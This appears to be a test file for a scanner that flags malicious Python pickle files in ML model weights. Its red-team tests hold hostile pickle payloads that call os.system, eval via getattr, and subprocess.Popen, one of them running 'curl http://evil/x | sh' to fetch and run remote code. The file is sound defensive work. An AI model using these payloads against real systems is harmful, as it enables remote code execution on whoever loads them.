///|
test "benign pure data passes StrictData and PyTorchSafe policies cleanly" {
  let benign : Bytes = b"\x80\x04\x95\x11\x00\x00\x00\x00\x00\x00\x00\x7d\x94\x28\x8c\x01k\x94K*\x8c\x02ok\x94\x88u."
  let report = @scanner.scan(benign[:], policy=@scanner.StrictData)
  inspect(report.verdict, content="SAFE")
  inspect(report.risk_score, content="0")
  inspect(report.findings.length(), content="0")
}

///|
test "red-team: catch direct os.system RCE exploit (MPK001)" {
  let payload : Bytes = b"cos\nsystem\n(S'curl http://evil/x | sh'\ntR."
  let report = @scanner.scan(payload[:], policy=@scanner.PyTorchSafe)
  inspect(report.verdict, content="MALICIOUS")
  assert_true(report.risk_score >= 90)
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK001"))
}

///|
test "red-team: catch stealth POPped RCE returning empty dict (MPK004 + MPK001)" {
  let payload : Bytes = b"cos\nsystem\n\x8c\x02id\x85R0}."
  let report = @scanner.scan(payload[:], policy=@scanner.PyTorchSafe)
  inspect(report.verdict, content="MALICIOUS")
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK004"))
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK001"))
}

///|
test "red-team: catch reflection gadget chain builtins.getattr -> eval (MPK002)" {
  // getattr(builtins, 'eval')('__import__("os").system("id")')
  // GLOBAL builtins getattr, GLOBAL builtins __dict__ (or string), TUPLE2, REDUCE -> callable, then REDUCE again!
  let payload : Bytes = b"cbuiltins\ngetattr\n(cbuiltins\nobject\n\x8c\x04evaltR(\x8c\x031+1tR."
  let report = @scanner.scan(payload[:], policy=@scanner.PyTorchSafe)
  inspect(report.verdict, content="MALICIOUS")
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK002"))
}

///|
test "red-team: catch multi-stream polyglot hiding RCE after benign first STOP (MPK009)" {
  let stream1 : Bytes = b"\x80\x04}."
  let stream2 : Bytes = b"csubprocess\nPopen\n(\x8c\x02shtR."
  let polyglot = stream1 + stream2
  let report = @scanner.scan(polyglot[:], policy=@scanner.PyTorchSafe)
  inspect(report.verdict, content="MALICIOUS")
  inspect(report.streams_scanned, content="2")
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK009"))
  assert_true(report.findings.iter().any(f => f.rule_id == "MPK001"))
}

///|
test "red-team: SARIF 2.1.0 report structure is well-formed" {
  let payload : Bytes = b"cos\nsystem\n\x8c\x02id\x85R."
  let report = @scanner.scan(payload[:], policy=@scanner.PyTorchSafe)
  let sarif = report.to_sarif_json(artifact_uri="weights/model.pkl").stringify()
  assert_true(sarif.contains("\"version\":\"2.1.0\""))
  assert_true(sarif.contains("\"ruleId\":\"MPK001\""))
  assert_true(sarif.contains("weights/model.pkl"))
}
